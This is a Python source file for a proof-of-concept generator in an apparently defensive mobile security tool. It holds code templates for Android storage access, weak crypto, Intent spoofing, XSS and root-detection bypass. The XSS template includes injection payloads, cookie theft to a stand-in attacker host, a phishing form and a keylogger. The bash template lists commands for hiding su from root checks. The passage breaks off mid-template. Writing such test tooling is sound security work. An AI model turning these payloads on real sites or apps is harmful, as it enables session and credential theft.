#!/usr/bin/env python3
"""
POC代码生成器 - Phase 7.7 组件
===================

此模块实现针对不同类型漏洞的概念验证代码自动生成功能。

功能特性：
1. 支持多种漏洞类型的POC生成
2. 多种编程语言支持
3. 不同复杂度级别的POC
4. 代码模板系统
5. 安全考虑（生成的POC仅用于验证，包含安全警告）
"""

import asyncio
import json
import logging
import re
from dataclasses import dataclass, field
from datetime import UTC, datetime
from enum import Enum, auto
from pathlib import Path
from typing import Any, Dict, List, Optional, Tuple, Union


# 日志配置
logger = logging.getLogger(__name__)


class VulnerabilityType(Enum):
    """漏洞类型枚举"""

    # Android特定漏洞
    INSECURE_STORAGE = auto()  # 不安全存储
    WEAK_CRYPTOGRAPHY = auto()  # 弱加密
    IMPROPER_AUTHENTICATION = auto()  # 不当认证
    INSUFFICIENT_TRANSPORT_SECURITY = auto()  # 传输安全不足
    IMPROPER_INPUT_VALIDATION = auto()  # 输入验证不当
    CODE_INJECTION = auto()  # 代码注入

    # 通用安全漏洞
    BUFFER_OVERFLOW = auto()  # 缓冲区溢出
    SQL_INJECTION = auto()  # SQL注入
    XSS = auto()  # 跨站脚本
    CSRF = auto()  # 跨站请求伪造
    PATH_TRAVERSAL = auto()  # 路径遍历
    PRIVILEGE_ESCALATION = auto()  # 权限提升

    # 移动应用特定
    DEEP_LINK_HIJACKING = auto()  # 深度链接劫持
    INTENT_SPOOFING = auto()  # Intent欺骗
    ROOT_DETECTION_BYPASS = auto()  # Root检测绕过
    DEBUGGING_ENABLED = auto()  # 调试启用

    # 网络安全
    MAN_IN_THE_MIDDLE = auto()  # 中间人攻击
    CERTIFICATE_PINNING_BYPASS = auto()  # 证书绑定绕过

    # 其他
    UNKNOWN = auto()  # 未知类型


class POCComplexity(Enum):
    """POC复杂度级别"""

    SIMPLE = "simple"  # 简单：基本概念验证
    STANDARD = "standard"  # 标准：完整验证流程
    DETAILED = "detailed"  # 详细：包含解释和变体


@dataclass
class POCGeneratorConfig:
    """POC生成器配置"""

    supported_languages: List[str] = field(
        default_factory=lambda: ["python", "java", "javascript", "bash"]
    )
    complexity_level: str = "standard"
    include_explanations: bool = True
    include_warnings: bool = True
    include_mitigations: bool = True
    output_format: str = "markdown"  # markdown, json, plain


@dataclass
class POCTemplate:
    """POC模板"""

    vulnerability_type: VulnerabilityType
    language: str
    complexity: POCComplexity
    template_code: str
    description: str
    requirements: List[str] = field(default_factory=list)
    warnings: List[str] = field(default_factory=list)
    mitigations: List[str] = field(default_factory=list)


class POCGenerator:
    """
    POC代码生成器
    ===========

    为发现的安全漏洞自动生成概念验证代码。
    """

    def __init__(self, config: Optional[POCGeneratorConfig] = None) -> None:
        """
        初始化POC生成器

        Args:
            config: POC生成配置
        """
        self.config = config or POCGeneratorConfig()
        self._templates: Dict[Tuple[VulnerabilityType, str], List[POCTemplate]] = {}
        self._initialized = False

        logger.info(f"POCGenerator initialized with languages: {self.config.supported_languages}")

    async def initialize(self) -> None:
        """初始化POC模板"""
        if self._initialized:
            return

        logger.info("Initializing POC templates...")

        # 加载内置模板
        await self._load_builtin_templates()

        self._initialized = True
        logger.info(f"POC templates loaded: {len(self._templates)} template sets")

    async def generate_poc(self, finding: Dict[str, Any]) -> Dict[str, Any]:
        """
        为指定发现生成POC代码

        Args:
            finding: 分析发现的漏洞信息

        Returns:
            包含POC代码和相关信息的字典
        """
        await self.initialize()

        try:
            # 识别漏洞类型
            vuln_type = self._identify_vulnerability_type(finding)

            # 选择最佳语言
            best_language = self._select_best_language(finding, vuln_type)

            # 获取模板
            template = self._get_template(vuln_type, best_language)

            if not template:
                logger.warning(f"No template found for {vuln_type.name} in {best_language}")
                return {
                    "success": False,
                    "error": f"No template available for {vuln_type.name} in {best_language}",
                    "vulnerability_type": vuln_type.name,
                    "language": best_language,
                }

            # 生成POC
            poc_code = await self._generate_poc_from_template(template, finding)

            # 构建结果
            result = {
                "success": True,
                "vulnerability_type": vuln_type.name,
                "language": best_language,
                "complexity": template.complexity.value,
                "poc_code": poc_code,
                "description": template.description,
                "requirements": template.requirements,
                "warnings": template.warnings,
                "mitigations": template.mitigations,
                "generation_timestamp": datetime.now(UTC).isoformat(),
                "finding_context": {
                    "title": finding.get("title", "Unknown"),
                    "severity": finding.get("severity", "UNKNOWN"),
                    "location": finding.get("location", "Unknown"),
                },
            }

            logger.debug(f"POC generated successfully for {vuln_type.name}")
            return result

        except Exception as e:
            logger.error(f"Failed to generate POC for finding: {e}")
            return {
                "success": False,
                "error": str(e),
                "finding_title": finding.get("title", "Unknown"),
            }

    def _identify_vulnerability_type(self, finding: Dict[str, Any]) -> VulnerabilityType:
        """识别漏洞类型"""
        title = finding.get("title", "").lower()
        description = finding.get("description", "").lower()
        finding_type = finding.get("type", "").lower()

        # 组合关键词
        content = f"{title} {description} {finding_type}"

        # 关键词映射
        keyword_mapping = {
            VulnerabilityType.INSECURE_STORAGE: [
                "storage",
                "shared preferences",
                "internal storage",
                "external storage",
                "unencrypted",
                "plaintext",
                "database",
                "sqlite",
            ],
            VulnerabilityType.WEAK_CRYPTOGRAPHY: [
                "crypto",
                "encryption",
                "weak",
                "md5",
                "sha1",
                "des",
                "rc4",
                "hardcoded key",
                "weak cipher",
                "cryptographic",
            ],
            VulnerabilityType.IMPROPER_AUTHENTICATION: [
                "authentication",
                "login",
                "credential",
                "password",
                "auth",
                "session",
                "token",
                "certificate",
            ],
            VulnerabilityType.INSUFFICIENT_TRANSPORT_SECURITY: [
                "transport",
                "tls",
                "ssl",
                "https",
                "http",
                "cleartext",
                "network",
                "communication",
                "certificate pinning",
            ],
            VulnerabilityType.IMPROPER_INPUT_VALIDATION: [
                "input validation",
                "sanitization",
                "filter",
                "escape",
                "user input",
                "parameter",
                "validation",
            ],
            VulnerabilityType.CODE_INJECTION: [
                "injection",
                "execute",
                "eval",
                "script",
                "command",
                "code execution",
                "payload",
            ],
            VulnerabilityType.BUFFER_OVERFLOW: [
                "buffer overflow",
                "stack overflow",
                "heap overflow",
                "memory corruption",
                "bounds check",
            ],
            VulnerabilityType.SQL_INJECTION: ["sql injection", "database", "query", "sql", "sqli"],
            VulnerabilityType.XSS: [
                "xss",
                "cross-site scripting",
                "script injection",
                "javascript injection",
                "dom",
            ],
            VulnerabilityType.DEEP_LINK_HIJACKING: [
                "deep link",
                "url scheme",
                "intent filter",
                "link hijacking",
            ],
            VulnerabilityType.INTENT_SPOOFING: [
                "intent",
                "broadcast",
                "receiver",
                "spoofing",
                "android intent",
            ],
            VulnerabilityType.ROOT_DETECTION_BYPASS: [
                "root detection",
                "root check",
                "jailbreak",
                "bypass",
            ],
            VulnerabilityType.DEBUGGING_ENABLED: ["debug", "debuggable", "development", "logging"],
        }

        # 计算匹配分数
        best_match = VulnerabilityType.UNKNOWN
        best_score = 0

        for vuln_type, keywords in keyword_mapping.items():
            score = 0
            for keyword in keywords:
                if keyword in content:
                    score += 1

            if score > best_score:
                best_score = score
                best_match = vuln_type

        logger.debug(f"Identified vulnerability type: {best_match.name} (score: {best_score})")
        return best_match

    def _select_best_language(self, finding: Dict[str, Any], vuln_type: VulnerabilityType) -> str:
        """选择最适合的编程语言"""
        # 基于漏洞类型的语言偏好
        language_preferences = {
            VulnerabilityType.INSECURE_STORAGE: ["java", "python"],
            VulnerabilityType.WEAK_CRYPTOGRAPHY: ["python", "java"],
            VulnerabilityType.IMPROPER_AUTHENTICATION: ["python", "javascript"],
            VulnerabilityType.INSUFFICIENT_TRANSPORT_SECURITY: ["python", "bash"],
            VulnerabilityType.CODE_INJECTION: ["python", "bash"],
            VulnerabilityType.SQL_INJECTION: ["python", "java"],
            VulnerabilityType.XSS: ["javascript", "python"],
            VulnerabilityType.DEEP_LINK_HIJACKING: ["java", "python"],
            VulnerabilityType.INTENT_SPOOFING: ["java", "python"],
            VulnerabilityType.ROOT_DETECTION_BYPASS: ["java", "python"],
            VulnerabilityType.DEBUGGING_ENABLED: ["bash", "python"],
        }

        preferred_languages = language_preferences.get(vuln_type, ["python"])

        # 优先选择有模板且支持的语言
        for lang in preferred_languages:
            if lang in self.config.supported_languages and (vuln_type, lang) in self._templates:
                return lang

        # 回退到第一个支持的语言（即使没有对应模板）
        for lang in preferred_languages:
            if lang in self.config.supported_languages:
                return lang

        # 最终回退
        return self.config.supported_languages[0] if self.config.supported_languages else "python"

    def _get_template(self, vuln_type: VulnerabilityType, language: str) -> Optional[POCTemplate]:
        """获取POC模板"""
        templates = self._templates.get((vuln_type, language), [])

        if not templates:
            # 尝试获取通用模板
            templates = self._templates.get((VulnerabilityType.UNKNOWN, language), [])

        if templates:
            # 根据复杂度选择模板
            complexity = POCComplexity(self.config.complexity_level)
            for template in templates:
                if template.complexity == complexity:
                    return template
            # 如果没有匹配的复杂度，返回第一个
            return templates[0]

        return None

    async def _generate_poc_from_template(
        self, template: POCTemplate, finding: Dict[str, Any]
    ) -> str:
        """从模板生成POC代码"""
        # 提取上下文信息
        context = {
            "finding_title": finding.get("title", "Unknown Vulnerability"),
            "finding_description": finding.get("description", "No description available"),
            "severity": finding.get("severity", "UNKNOWN"),
            "location": finding.get("location", "Unknown location"),
            "evidence": finding.get("evidence", []),
            "timestamp": datetime.now(UTC).strftime("%Y-%m-%d %H:%M:%S UTC"),
        }

        # 替换模板变量
        poc_code = template.template_code

        # 基本变量替换
        for key, value in context.items():
            placeholder = f"{{{{{key}}}}}"
            poc_code = poc_code.replace(placeholder, str(value))

        # 特殊处理：证据信息
        if "{{evidence_details}}" in poc_code:
            evidence_details = self._format_evidence(context["evidence"])
            poc_code = poc_code.replace("{{evidence_details}}", evidence_details)

        # 添加安全警告头部
        warning_header = self._generate_warning_header(template.language)
        poc_code = warning_header + "\n\n" + poc_code

        return poc_code

    def _format_evidence(self, evidence: List[Dict[str, Any]]) -> str:
        """格式化证据信息"""
        if not evidence:
            return "No specific evidence available"

        formatted_evidence = []
        for i, item in enumerate(evidence[:3]):  # 限制显示前3个证据
            if isinstance(item, dict):
                location = item.get("location", "Unknown")
                description = item.get("description", "No description")
                formatted_evidence.append(
                    f"{i + 1}. Location: {location}\n   Description: {description}"
                )
            else:
                formatted_evidence.append(f"{i + 1}. {item!s}")

        return "\n".join(formatted_evidence)

    def _generate_warning_header(self, language: str) -> str:
        """生成安全警告头部"""
        warning_text = [
            "SECURITY WARNING: This is a Proof of Concept (POC) code",
            "FOR EDUCATIONAL AND AUTHORIZED TESTING PURPOSES ONLY",
            "Do NOT use this code for malicious activities",
            "Ensure you have proper authorization before testing",
        ]

        comment_styles = {"python": "#", "java": "//", "javascript": "//", "bash": "#"}

        comment_prefix = comment_styles.get(language, "#")

        header_lines = [f"{comment_prefix} {'=' * 60}"]
        for line in warning_text:
            header_lines.append(f"{comment_prefix} {line}")
        header_lines.append(f"{comment_prefix} {'=' * 60}")

        return "\n".join(header_lines)

    async def _load_builtin_templates(self) -> None:
        """加载内置POC模板"""
        logger.debug("Loading builtin POC templates...")

        # Python模板
        await self._add_python_templates()

        # Java模板
        await self._add_java_templates()

        # JavaScript模板
        await self._add_javascript_templates()

        # Bash模板
        await self._add_bash_templates()

        logger.debug(f"Loaded {len(self._templates)} template categories")

    async def _add_python_templates(self) -> None:
        """添加Python POC模板"""

        # 不安全存储 POC
        insecure_storage_template = POCTemplate(
            vulnerability_type=VulnerabilityType.INSECURE_STORAGE,
            language="python",
            complexity=POCComplexity.STANDARD,
            template_code='''#!/usr/bin/env python3
"""
Insecure Storage POC - {{finding_title}}
Generated: {{timestamp}}
Severity: {{severity}}
Location: {{location}}
"""

import os
import sqlite3
from pathlib import Path

def demonstrate_insecure_storage_access():
    """
    Demonstrates potential access to insecurely stored data.

    This POC attempts to:
    1. Access shared preferences files
    2. Read unencrypted database files
    3. Extract sensitive information from storage
    """

    print("=== Insecure Storage Access POC ===")
    print(f"Target: {{finding_title}}")
    print(f"Evidence: {{evidence_details}}")

    # Common Android storage locations (requires root/debugging)
    storage_paths = [
        "/data/data/{{package_name}}/shared_prefs/",
        "/data/data/{{package_name}}/databases/",
        "/sdcard/Android/data/{{package_name}}/",
    ]

    for path in storage_paths:
        print(f"\\nChecking: {path}")
        if os.path.exists(path):
            print(f"[FOUND] Directory exists: {path}")
            try:
                files = os.listdir(path)
                for file in files[:5]:  # Limit output
                    print(f"  - {file}")
            except PermissionError:
                print("  [INFO] Permission denied - requires root access")
        else:
            print(f"  [INFO] Directory not found: {path}")

    # Database examination example
    print("\\n=== Database Analysis ===")
    db_path = "/data/data/{{package_name}}/databases/app.db"
    if os.path.exists(db_path):
        try:
            conn = sqlite3.connect(db_path)
            cursor = conn.cursor()

            # Get table names
            cursor.execute("SELECT name FROM sqlite_master WHERE type='table';")
            tables = cursor.fetchall()

            print("Tables found:")
            for table in tables:
                print(f"  - {table[0]}")

                # Sample data from each table
                try:
                    # 使用白名单校验防止SQL注入
                    table_name = table[0]
                    if table_name.isidentifier():
                        cursor.execute(f"SELECT * FROM [{table_name}] LIMIT 3;")
                        rows = cursor.fetchall()
                    else:
                        rows = []
                    if rows:
                        print(f"    Sample data: {rows[0]}")
                except Exception:
                    print(f"    Could not read from {table[0]}")

            conn.close()

        except Exception as e:
            print(f"Database access failed: {e}")

if __name__ == "__main__":
    demonstrate_insecure_storage_access()
''',
            description="Demonstrates how to access insecurely stored data in Android applications",
            requirements=[
                "python3",
                "sqlite3",
                "adb (for device access)",
                "root access or debugging enabled",
            ],
            warnings=[
                "Requires device root access or debugging enabled",
                "Only test on applications you own or have permission to test",
                "May require physical device access",
            ],
            mitigations=[
                "Use Android Keystore for sensitive data",
                "Encrypt data before storing",
                "Use appropriate file permissions",
                "Avoid storing sensitive data in external storage",
            ],
        )

        # 弱加密 POC
        weak_crypto_template = POCTemplate(
            vulnerability_type=VulnerabilityType.WEAK_CRYPTOGRAPHY,
            language="python",
            complexity=POCComplexity.STANDARD,
            template_code='''#!/usr/bin/env python3
"""
Weak Cryptography POC - {{finding_title}}
Generated: {{timestamp}}
Severity: {{severity}}
Location: {{location}}
"""

import hashlib
import time
from Crypto.Cipher import DES

def demonstrate_weak_crypto_attack():
    """
    Demonstrates attacks against weak cryptographic implementations.

    This POC shows:
    1. MD5 collision attacks
    2. DES brute force
    3. Weak key detection
    """

    print("=== Weak Cryptography Attack POC ===")
    print(f"Target: {{finding_title}}")
    print(f"Evidence: {{evidence_details}}")

    # MD5 collision demonstration
    print("\\n1. MD5 Weakness Demonstration")
    test_data = "example_password"
    md5_hash = hashlib.md5(test_data.encode()).hexdigest()
    print(f"MD5 Hash of '{test_data}': {md5_hash}")
    print("MD5 is vulnerable to collision attacks and should not be used for security")

    # DES weakness demonstration
    print("\\n2. DES Encryption Weakness")
    key = b'weakkey8'  # 8-byte DES key
    plaintext = b'secret_data_to_encrypt'

    # Pad plaintext to multiple of 8 bytes
    while len(plaintext) % 8 != 0:
        plaintext += b' '

    cipher = DES.new(key, DES.MODE_ECB)
    ciphertext = cipher.encrypt(plaintext)

    print(f"Original: {plaintext}")
    print(f"DES Encrypted: {ciphertext.hex()}")
    print("DES uses only 56-bit effective key length and is easily breakable")

    # Brute force simulation (simplified)
    print("\\n3. Brute Force Simulation")
    start_time = time.time()

    # Simulate checking common weak keys
    weak_keys = [
        b'password', b'12345678', b'qwerty12', b'admin123'
    ]

    for weak_key in weak_keys:
        if len(weak_key) == 8:
            try:
                test_cipher = DES.new(weak_key, DES.MODE_ECB)
                decrypted = test_cipher.decrypt(ciphertext)
                if b'secret_data' in decrypted:
                    print(f"[FOUND] Weak key detected: {weak_key}")
                    break
            except Exception:
                continue

    elapsed = time.time() - start_time
    print(f"Brute force check completed in {elapsed:.3f} seconds")

    print("\\n=== Recommendations ===")
    print("- Use AES-256 instead of DES")
    print("- Use SHA-256 or better instead of MD5")
    print("- Implement proper key derivation (PBKDF2, scrypt, or Argon2)")
    print("- Use cryptographically secure random number generation")

if __name__ == "__main__":
    demonstrate_weak_crypto_attack()
''',
            description="Demonstrates attacks against weak cryptographic implementations",
            requirements=["python3", "pycryptodome"],
            warnings=[
                "Only test against applications you own or have permission to test",
                "This demonstrates real attack techniques",
            ],
            mitigations=[
                "Use modern encryption algorithms (AES-256)",
                "Use secure hash functions (SHA-256 or better)",
                "Implement proper key derivation functions",
                "Use cryptographically secure random number generators",
            ],
        )

        # 添加到模板字典
        self._templates[(VulnerabilityType.INSECURE_STORAGE, "python")] = [
            insecure_storage_template
        ]
        self._templates[(VulnerabilityType.WEAK_CRYPTOGRAPHY, "python")] = [weak_crypto_template]

    async def _add_java_templates(self) -> None:
        """添加Java POC模板"""

        # Intent欺骗 POC
        intent_spoofing_template = POCTemplate(
            vulnerability_type=VulnerabilityType.INTENT_SPOOFING,
            language="java",
            complexity=POCComplexity.STANDARD,
            template_code="""/*
 * Intent Spoofing POC - {{finding_title}}
 * Generated: {{timestamp}}
 * Severity: {{severity}}
 * Location: {{location}}
 */

package com.security.poc;

import android.app.Activity;
import android.content.Intent;
import android.os.Bundle;
import android.util.Log;

/**
 * Demonstrates Intent spoofing vulnerabilities.
 *
 * This POC shows how malicious applications can:
 * 1. Intercept and modify Intents
 * 2. Send crafted Intents to vulnerable components
 * 3. Extract sensitive data from Intent extras
 */
public class IntentSpoofingPOC extends Activity {

    private static final String TAG = "IntentSpoofingPOC";

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);

        Log.d(TAG, "=== Intent Spoofing POC ===");
        Log.d(TAG, "Target: {{finding_title}}");
        Log.d(TAG, "Evidence: {{evidence_details}}");

        // Demonstrate Intent interception
        demonstrateIntentInterception();

        // Demonstrate malicious Intent creation
        demonstrateMaliciousIntent();

        // Demonstrate data extraction
        demonstrateDataExtraction();
    }

    /**
     * Demonstrates how to intercept Intents meant for other components
     */
    private void demonstrateIntentInterception() {
        Log.d(TAG, "\\n1. Intent Interception Demonstration");

        // Create an Intent filter that might intercept legitimate Intents
        // This would typically be done in AndroidManifest.xml
        Log.d(TAG, "Malicious app can register Intent filters to intercept:");
        Log.d(TAG, "- Custom actions: com.targetapp.ACTION_SENSITIVE");
        Log.d(TAG, "- Implicit Intents with specific categories");
        Log.d(TAG, "- Deep links and URL schemes");

        // Example of data that might be intercepted
        Intent interceptedIntent = getIntent();
        if (interceptedIntent != null) {
            Bundle extras = interceptedIntent.getExtras();
            if (extras != null) {
                for (String key : extras.keySet()) {
                    Object value = extras.get(key);
                    Log.d(TAG, "Intercepted data: " + key + " = " + value);
                }
            }
        }
    }

    /**
     * Demonstrates creation of malicious Intents
     */
    private void demonstrateMaliciousIntent() {
        Log.d(TAG, "\\n2. Malicious Intent Creation");

        // Create Intent targeting vulnerable component
        Intent maliciousIntent = new Intent();
        maliciousIntent.setAction("com.targetapp.ACTION_SENSITIVE");
        maliciousIntent.setPackage("{{package_name}}");

        // Add crafted data
        maliciousIntent.putExtra("user_id", "admin");
        maliciousIntent.putExtra("privilege_level", "superuser");
        maliciousIntent.putExtra("bypass_auth", true);
        maliciousIntent.putExtra("payload", "../../../sensitive_file.txt");

        Log.d(TAG, "Crafted malicious Intent with:");
        Log.d(TAG, "- Elevated privileges");
        Log.d(TAG, "- Authentication bypass flags");
        Log.d(TAG, "- Path traversal payloads");

        try {
            // In a real attack, this would be sent to the vulnerable component
            // startActivity(maliciousIntent);
            Log.d(TAG, "Intent ready to send to vulnerable component");
        } catch (Exception e) {
            Log.e(TAG, "Failed to send malicious Intent: " + e.getMessage());
        }
    }

    /**
     * Demonstrates extraction of sensitive data from Intents
     */
    private void demonstrateDataExtraction() {
        Log.d(TAG, "\\n3. Sensitive Data Extraction");

        Intent receivedIntent = getIntent();
        if (receivedIntent != null) {
            // Extract common sensitive data types
            extractAuthenticationData(receivedIntent);
            extractPersonalData(receivedIntent);
            extractFinancialData(receivedIntent);
        }

        Log.d(TAG, "\\n=== Recommendations ===");
        Log.d(TAG, "- Use explicit Intents instead of implicit ones");
        Log.d(TAG, "- Validate all Intent data before processing");
        Log.d(TAG, "- Set android:exported='false' for internal components");
        Log.d(TAG, "- Use permission-based protection for sensitive components");
        Log.d(TAG, "- Avoid sending sensitive data through Intents");
    }

    private void extractAuthenticationData(Intent intent) {
        String[] authKeys = {"username", "password", "token", "session_id", "api_key"};

        Log.d(TAG, "Checking for authentication data:");
        for (String key : authKeys) {
            String value = intent.getStringExtra(key);
            if (value != null) {
                Log.w(TAG, "[SENSITIVE] Found " + key + ": " +
                          value.substring(0, Math.min(3, value.length())) + "***");
            }
        }
    }

    private void extractPersonalData(Intent intent) {
        String[] personalKeys = {"email", "phone", "name", "address", "ssn"};

        Log.d(TAG, "Checking for personal data:");
        for (String key : personalKeys) {
            String value = intent.getStringExtra(key);
            if (value != null) {
                Log.w(TAG, "[SENSITIVE] Found " + key + ": " +
                          value.substring(0, Math.min(2, value.length())) + "***");
            }
        }
    }

    private void extractFinancialData(Intent intent) {
        String[] financialKeys = {"credit_card", "bank_account", "transaction_id", "amount"};

        Log.d(TAG, "Checking for financial data:");
        for (String key : financialKeys) {
            String value = intent.getStringExtra(key);
            if (value != null) {
                Log.w(TAG, "[SENSITIVE] Found " + key + ": ***REDACTED***");
            }
        }
    }
}
""",
            description="Demonstrates Intent spoofing attacks against Android applications",
            requirements=["Android SDK", "Android Studio", "Test device or emulator"],
            warnings=[
                "Only test on applications you own or have permission to test",
                "Requires Android development environment",
                "May require app installation for full testing",
            ],
            mitigations=[
                "Use explicit Intents instead of implicit ones",
                "Validate all Intent data before processing",
                "Set android:exported='false' for internal components",
                "Use permission-based protection for sensitive components",
            ],
        )

        self._templates[(VulnerabilityType.INTENT_SPOOFING, "java")] = [intent_spoofing_template]

    async def _add_javascript_templates(self) -> None:
        """添加JavaScript POC模板"""

        # XSS POC
        xss_template = POCTemplate(
            vulnerability_type=VulnerabilityType.XSS,
            language="javascript",
            complexity=POCComplexity.STANDARD,
            template_code="""/*
 * Cross-Site Scripting (XSS) POC - {{finding_title}}
 * Generated: {{timestamp}}
 * Severity: {{severity}}
 * Location: {{location}}
 */

/**
 * Demonstrates XSS vulnerabilities in web components.
 *
 * This POC shows:
 * 1. Basic XSS payload injection
 * 2. Cookie stealing
 * 3. DOM manipulation
 * 4. Keylogging simulation
 */

console.log("=== XSS POC ===");
console.log("Target: {{finding_title}}");
console.log("Evidence: {{evidence_details}}");

// 1. Basic XSS payload demonstration
function demonstrateBasicXSS() {
    console.log("\\n1. Basic XSS Payload Demonstration");

    // Common XSS payloads
    const payloads = [
        "<script>alert('XSS')</script>",
        "<img src=x onerror=alert('XSS')>",
        "javascript:alert('XSS')",
        "<svg onload=alert('XSS')>",
        "';alert('XSS');//"
    ];

    console.log("Common XSS payloads:");
    payloads.forEach((payload, index) => {
        console.log(`${index + 1}. ${payload}`);
    });

    // Simulate payload injection
    try {
        const vulnerableDiv = document.createElement('div');
        vulnerableDiv.innerHTML = "<script>console.log('XSS executed!')</script>";
        console.log("XSS payload injected into DOM");
    } catch (error) {
        console.log("XSS injection blocked by browser security");
    }
}

// 2. Cookie stealing demonstration
function demonstrateCookieStealing() {
    console.log("\\n2. Cookie Stealing Demonstration");

    // Get all cookies
    const cookies = document.cookie;
    if (cookies) {
        console.log("Available cookies:");
        console.log(cookies);

        // Simulate sending cookies to attacker server
        const attackerURL = "https://attacker-server.example.com/steal";
        const payload = btoa(cookies); // Base64 encode

        console.log(`Cookies would be sent to: ${attackerURL}`);
        console.log(`Encoded payload: ${payload.substring(0, 20)}...`);

        // In a real attack:
        // fetch(attackerURL + "?data=" + payload, {mode: 'no-cors'});
    } else {
        console.log("No cookies available to steal");
    }
}

// 3. DOM manipulation demonstration
function demonstrateDOMManipulation() {
    console.log("\\n3. DOM Manipulation Demonstration");

    // Create malicious elements
    const maliciousForm = document.createElement('form');
    maliciousForm.method = 'POST';
    maliciousForm.action = 'https://attacker-server.example.com/phish';
    maliciousForm.innerHTML = `
        <h3>Security Update Required</h3>
        <p>Please enter your credentials to continue:</p>
        <input type="text" name="username" placeholder="Username" required>
        <input type="password" name="password" placeholder="Password" required>
        <button type="submit">Update Security</button>
    `;

    console.log("Created malicious phishing form");
    console.log("Form would be injected into page to steal credentials");

    // Modify existing page content
    const existingElements = document.querySelectorAll('h1, h2, h3');
    if (existingElements.length > 0) {
        console.log(`Found ${existingElements.length} heading elements that could be modified`);
        console.log("Attacker could replace legitimate content with malicious content");
    }
}

// 4. Keylogger simulation
function demonstrateKeylogging() {
    console.log("\\n4. Keylogging Simulation");

    let keystrokes = [];

    function keylogger(event) {
        const keystroke = {
            key: event.key,
            timestamp: new Date().toISOString(),
            target: event.target.tagName
        };

        keystrokes.push(keystroke);

        // Log sensitive form inputs
        if (event.target.type === 'password' ||
            event.target.name.includes('password') ||
            event.target.name.includes('pin')) {
            console.log("Password field keystroke captured");
        }

        // Simulate sending data periodically
        if (keystrokes.length >= 10) {
            console.log(`${keystrokes.length} keystrokes captured`);
            console.log("Data would be sent to attacker server");
            keystrokes = []; // Clear buffer
        }
    }

    // In a real attack, this would be attached to the document
    console.log("Keylogger would be attached to capture all keystrokes");
    console.log("Use: document.addEventListener('keydown', keylogger);");
}

// 5. Session hijacking demonstration
function demonstrateSessionHijacking() {
    console.log("\\n5. Session Hijacking Demonstration");

    // Get session storage
    for (let i = 0; i < sessionStorage.length; i++) {
        const key = sessionStorage.key(i);
        const value = sessionStorage.getItem(key);
        console.log(`Session storage: ${key} = ${value.substring(0, 10)}...`);
    }

    // Get local storage
    for (let i = 0; i < localStorage.length; i++) {
        const key = localStorage.key(i);
        const value = localStorage.getItem(key);
        console.log(`Local storage: ${key} = ${value.substring(0, 10)}...`);
    }

    console.log("Session data would be stolen and sent to attacker");
}

// Main execution
function runXSSPOC() {
    try {
        demonstrateBasicXSS();
        demonstrateCookieStealing();
        demonstrateDOMManipulation();
        demonstrateKeylogging();
        demonstrateSessionHijacking();

        console.log("\\n=== Recommendations ===");
        console.log("- Sanitize all user input before displaying");
        console.log("- Use Content Security Policy (CSP)");
        console.log("- Escape HTML entities in user content");
        console.log("- Validate input on both client and server side");
        console.log("- Use HTTPOnly cookies to prevent XSS cookie theft");

    } catch (error) {
        console.error("POC execution error:", error);
    }
}

// Execute POC
runXSSPOC();
""",
            description="Demonstrates Cross-Site Scripting (XSS) attack vectors",
            requirements=["Modern web browser", "Developer console access"],
            warnings=[
                "Only test on websites you own or have permission to test",
                "Do not use for malicious purposes",
                "Some payloads may be blocked by modern browsers",
            ],
            mitigations=[
                "Implement proper input sanitization",
                "Use Content Security Policy (CSP)",
                "Escape HTML entities in user content",
                "Set HTTPOnly flag on cookies",
            ],
        )

        self._templates[(VulnerabilityType.XSS, "javascript")] = [xss_template]

    async def _add_bash_templates(self) -> None:
        """添加Bash POC模板"""

        # Root检测绕过 POC
        root_bypass_template = POCTemplate(
            vulnerability_type=VulnerabilityType.ROOT_DETECTION_BYPASS,
            language="bash",
            complexity=POCComplexity.STANDARD,
            template_code="""#!/bin/bash
#
# Root Detection Bypass POC - {{finding_title}}
# Generated: {{timestamp}}
# Severity: {{severity}}
# Location: {{location}}
#

echo "=== Root Detection Bypass POC ==="
echo "Target: {{finding_title}}"
echo "Evidence: {{evidence_details}}"

# Function to check current root status
check_root_status() {
    echo "\\n1. Current Root Status Check"

    if [ "$EUID" -eq 0 ]; then
        echo "[STATUS] Running as root"
    else
        echo "[STATUS] Running as non-root user"
    fi

    # Check for su binary
    if command -v su >/dev/null 2>&1; then
        echo "[FOUND] su binary available"
    else
        echo "[INFO] su binary not found"
    fi

    # Check for common root indicators
    ROOT_INDICATORS=(
        "/system/bin/su"
        "/system/xbin/su"
        "/sbin/su"
        "/system/app/Superuser.apk"
        "/system/app/SuperSU.apk"
        "/system/etc/init.d/99SuperSUDaemon"
    )

    echo "\\nChecking common root indicators:"
    for indicator in "${ROOT_INDICATORS[@]}"; do
        if [ -f "$indicator" ] || [ -d "$indicator" ]; then
            echo "[FOUND] $indicator"
        else
            echo "[CLEAN] $indicator not found"
        fi
    done
}

# Function to demonstrate root detection bypass techniques
demonstrate_bypass_techniques() {
    echo "\\n2. Root Detection Bypass Techniques"

    # Technique 1: Hide su binary
    echo "\\n2.1 Su Binary Hiding"
    echo "Technique: Rename or move su binary temporarily"
    echo "Command: mv /system/bin/su /system/bin/su.backup"
    echo "Restore: mv /system/bin/su.backup /system/bin/su"

    # Technique 2: Process hiding
    echo "\\n2.2 Process Hiding"
    echo "Technique: Hide root-related processes from detection"
    ps aux | grep -E "(su|supersu|magisk|xposed)" | head -5
    echo "Root processes could be hidden using process name spoofing"

    # Technique 3: Property manipulation
    echo "\\n2.3 System Property Manipulation"
    echo "Technique: Modify system properties that indicate root"
    echo "Properties to modify:"
    echo "  - ro.debuggable"
    echo "  - ro.secure"
    echo "  - service.adb.root"

    # Check current properties (if available)
    if command -v getprop >/dev/null 2>&1; then
        echo "\\nCurrent security-related properties:"
        getprop ro.debuggable 2>/dev/null || echo "ro.debuggable: not accessible"
        getprop ro.secure 2>/dev/null || echo "ro.secure: not accessible"
        getprop service.adb.root 2>/dev/null || echo "service.adb.root: not accessible"
    fi

    # Technique 4: File system hiding
    echo "\\n2.4 File System Hiding"
    echo "Technique: Use mount namespaces to hide root files"
    echo "Command: mount --bind /dev/null /system/bin/su"
    echo "This would temporarily hide the su binary from file checks"
}

# Function to test application root detection
test_app_root_detection() {
    echo "\\n3. Application Root Detection Testing"

    PACKAGE_NAME="{{package_name}}"

    if [ -n "$PACKAGE_NAME" ] && [ "$PACKAGE_NAME" != "{{package_name}}" ]; then
        echo "Testing package: $PACKAGE_NAME"

        # Launch app and monitor for root detection
        echo "\\n3.1 Launch application"
        echo "Command: am start -n $PACKAGE_NAME/.MainActivity"

        # Monitor logcat for root detection messages
        echo "\\n3.2 Monitor for root detection"
